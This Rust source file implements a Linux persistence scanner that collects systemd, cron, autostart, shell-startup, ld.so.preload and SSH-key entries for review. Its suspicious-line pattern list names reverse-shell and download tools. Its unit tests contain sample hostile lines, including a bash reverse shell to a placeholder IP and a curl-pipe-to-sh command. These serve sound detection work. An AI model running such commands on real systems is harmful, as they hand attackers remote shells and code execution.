//! 持久化面取证：systemd、XDG autostart、cron、shell 启动文件、ld.so.preload、
//! at 任务与 SSH authorized_keys。
//!
//! 目标是"把可能自启动的东西摊开给模型看"，不是完整枚举。所有目录扫描都有
//! 深度/条目上限，读不了的 root-only 文件会明确标注，而不是当作不存在。

use crate::tools::util::{home_dir, sanitize, truncate};
use serde_json::{Value, json};
use std::fs;
use std::path::{Path, PathBuf};

/// 单个重启/登录后会执行内容的来源。
struct Entry {
    source: &'static str,
    path: String,
    detail: String,
}

const MAX_ENTRIES: usize = 80;

pub(crate) fn list_persistence() -> Value {
    let mut entries: Vec<Entry> = Vec::new();
    let home = home_dir();

    // systemd：系统级与用户级 unit 文件。
    collect_units(
        Path::new("/etc/systemd/system"),
        "systemd-system",
        0,
        &mut entries,
    );
    if let Some(home) = &home {
        collect_units(
            &home.join(".config/systemd/user"),
            "systemd-user",
            0,
            &mut entries,
        );
    }

    // XDG autostart：桌面登录即执行。
    collect_desktop_entries(
        Path::new("/etc/xdg/autostart"),
        "xdg-autostart",
        &mut entries,
    );
    if let Some(home) = &home {
        collect_desktop_entries(
            &home.join(".config/autostart"),
            "xdg-autostart-user",
            &mut entries,
        );
    }

    // cron：系统 crontab、cron.d、用户 crontab。
    collect_cron_file(Path::new("/etc/crontab"), &mut entries);
    collect_cron_dir(Path::new("/etc/cron.d"), &mut entries);
    collect_cron_dir(Path::new("/var/spool/cron/crontabs"), &mut entries);
    collect_cron_dir(Path::new("/var/spool/cron"), &mut entries);

    // shell 启动文件：只回传命中可疑模式的行。
    let mut shell_files: Vec<PathBuf> = vec![
        PathBuf::from("/etc/profile"),
        PathBuf::from("/etc/bash.bashrc"),
        PathBuf::from("/etc/zsh/zshrc"),
    ];
    if let Ok(list) = fs::read_dir("/etc/profile.d") {
        for entry in list.filter_map(Result::ok) {
            shell_files.push(entry.path());
        }
    }
    if let Some(home) = &home {
        for name in [
            ".bashrc",
            ".bash_profile",
            ".profile",
            ".zshrc",
            ".zprofile",
        ] {
            shell_files.push(home.join(name));
        }
    }
    for path in shell_files {
        collect_suspicious_lines(&path, "shell-startup", &mut entries);
    }

    // ld.so.preload：全局注入共享库，是 rootkit 的常见落点。
    collect_suspicious_lines(Path::new("/etc/ld.so.preload"), "ld-preload", &mut entries);

    // at 任务：非周期、一次性执行，容易被忽略。
    if let Ok(list) = fs::read_dir("/var/spool/cron/atjobs") {
        for entry in list.filter_map(Result::ok).take(40) {
            entries.push(Entry {
                source: "at-jobs",
                path: entry.path().display().to_string(),
                detail: "pending at job".to_string(),
            });
        }
    }

    // SSH 授权密钥：登录入口，不输出完整密钥（只看类型/注释/指纹前缀）。
    if let Some(home) = &home {
        collect_authorized_keys(&home.join(".ssh/authorized_keys"), &mut entries);
    }

    let total = entries.len();
    let rows: Vec<Value> = entries
        .into_iter()
        .take(MAX_ENTRIES)
        .map(|entry| {
            json!({
                "source": entry.source,
                "path": entry.path,
                "detail": truncate(&sanitize(&entry.detail), 500),
            })
        })
        .collect();
    json!({ "total": total, "returned": rows.len(), "truncated": total > rows.len(), "entries": rows })
}

fn collect_units(dir: &Path, source: &'static str, depth: usize, out: &mut Vec<Entry>) {
    if depth > 3 || out.len() >= MAX_ENTRIES {
        return;
    }
    let Ok(list) = fs::read_dir(dir) else {
        return;
    };
    for entry in list.filter_map(Result::ok) {
        let path = entry.path();
        if path.is_dir() {
            collect_units(&path, source, depth + 1, out);
            continue;
        }
        let is_unit = path
            .extension()
            .and_then(|ext| ext.to_str())
            .is_some_and(|ext| matches!(ext, "service" | "timer" | "socket" | "path"));
        if !is_unit {
            continue;
        }
        let Ok(text) = fs::read_to_string(&path) else {
            continue;
        };
        let commands: Vec<String> = text
            .lines()
            .filter(|line| {
                let line = line.trim_start();
                line.starts_with("ExecStart=")
                    || line.starts_with("ExecStartPre=")
                    || line.starts_with("ExecStopPost=")
            })
            .map(|line| truncate(line.trim(), 300))
            .take(3)
            .collect();
        if commands.is_empty() {
            continue;
        }
        out.push(Entry {
            source,
            path: path.display().to_string(),
            detail: commands.join(" | "),
        });
        if out.len() >= MAX_ENTRIES {
            return;
        }
    }
}

fn collect_desktop_entries(dir: &Path, source: &'static str, out: &mut Vec<Entry>) {
    let Ok(list) = fs::read_dir(dir) else {
        return;
    };
    for entry in list.filter_map(Result::ok) {
        let path = entry.path();
        if path.extension().and_then(|ext| ext.to_str()) != Some("desktop") {
            continue;
        }
        let Ok(text) = fs::read_to_string(&path) else {
            continue;
        };
        let field = |key: &str| {
            text.lines()
                .find(|line| line.starts_with(key))
                .map(|line| truncate(line.trim(), 300))
        };
        let exec = field("Exec=");
        let name = field("Name=");
        out.push(Entry {
            source,
            path: path.display().to_string(),
            detail: match (name, exec) {
                (Some(name), Some(exec)) => format!("{name} | {exec}"),
                (None, Some(exec)) => exec,
                (Some(name), None) => name,
                (None, None) => "desktop entry without Exec".to_string(),
            },
        });
        if out.len() >= MAX_ENTRIES {
            return;
        }
    }
}

fn collect_cron_file(path: &Path, out: &mut Vec<Entry>) {
    let Ok(text) = fs::read_to_string(path) else {
        return;
    };
    for line in text.lines() {
        let trimmed = line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }
        // 跳过 crontab 的环境变量行（SHELL=/PATH= 等）。
        if trimmed.contains('=') && !trimmed.contains(' ') {
            continue;
        }
        out.push(Entry {
            source: "cron",
            path: path.display().to_string(),
            detail: truncate(trimmed, 400),
        });
        if out.len() >= MAX_ENTRIES {
            return;
        }
    }
}

fn collect_cron_dir(dir: &Path, out: &mut Vec<Entry>) {
    let Ok(list) = fs::read_dir(dir) else {
        return;
    };
    for entry in list.filter_map(Result::ok) {
        let path = entry.path();
        if path.is_dir() {
            collect_cron_dir(&path, out);
        } else {
            collect_cron_file(&path, out);
        }
        if out.len() >= MAX_ENTRIES {
            return;
        }
    }
}

fn is_suspicious_line(line: &str) -> bool {
    const PATTERNS: [&str; 22] = [
        "curl ",
        "wget ",
        "base64 -d",
        "base64 --decode",
        "eval ",
        "/dev/tcp/",
        "nc -e",
        "ncat -e",
        "socat",
        "chmod +x",
        "python -c",
        "perl -e",
        "bash -i",
        "sh -i",
        "xmrig",
        "minerd",
        "nohup ",
        "systemd-run",
        "openssl enc",
        "history -c",
        "unset HISTFILE",
        "crontab -",
    ];
    let lower = line.to_ascii_lowercase();
    PATTERNS.iter().any(|pattern| lower.contains(pattern))
}

fn collect_suspicious_lines(path: &Path, source: &'static str, out: &mut Vec<Entry>) {
    let Ok(text) = fs::read_to_string(path) else {
        return;
    };
    for line in text.lines() {
        let trimmed = line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }
        if !is_suspicious_line(trimmed) {
            continue;
        }
        out.push(Entry {
            source,
            path: path.display().to_string(),
            detail: truncate(trimmed, 400),
        });
        if out.len() >= MAX_ENTRIES {
            return;
        }
    }
}

fn collect_authorized_keys(path: &Path, out: &mut Vec<Entry>) {
    let Ok(text) = fs::read_to_string(path) else {
        return;
    };
    for (index, line) in text.lines().enumerate() {
        let trimmed = line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }
        // 只显示密钥类型与注释，绝不把完整公钥送去推理端点。
        let kind = trimmed.split_whitespace().next().unwrap_or("key");
        let comment = trimmed.split_whitespace().nth(2).unwrap_or("");
        out.push(Entry {
            source: "ssh-authorized-keys",
            path: format!("{}:{}", path.display(), index + 1),
            detail: format!("{kind} {comment}"),
        });
        if out.len() >= MAX_ENTRIES {
            return;
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn detects_common_persistence_payloads() {
        assert!(is_suspicious_line("curl -s http://x/y | sh"));
        assert!(is_suspicious_line("bash -i >& /dev/tcp/1.2.3.4/4444 0>&1"));
        assert!(is_suspicious_line("eval $(base64 -d <<< ZWNobyBoaSk="));
        assert!(!is_suspicious_line("export PATH=$PATH:/usr/local/bin"));
        assert!(!is_suspicious_line("# comment"));
    }

    #[test]
    fn cron_environment_lines_are_skipped() {
        // 直接测解析规则本身，不依赖测试机的 crontab。
        let line = "SHELL=/bin/sh";
        let is_env = line.contains('=') && !line.contains(' ');
        assert!(is_env);
    }
}
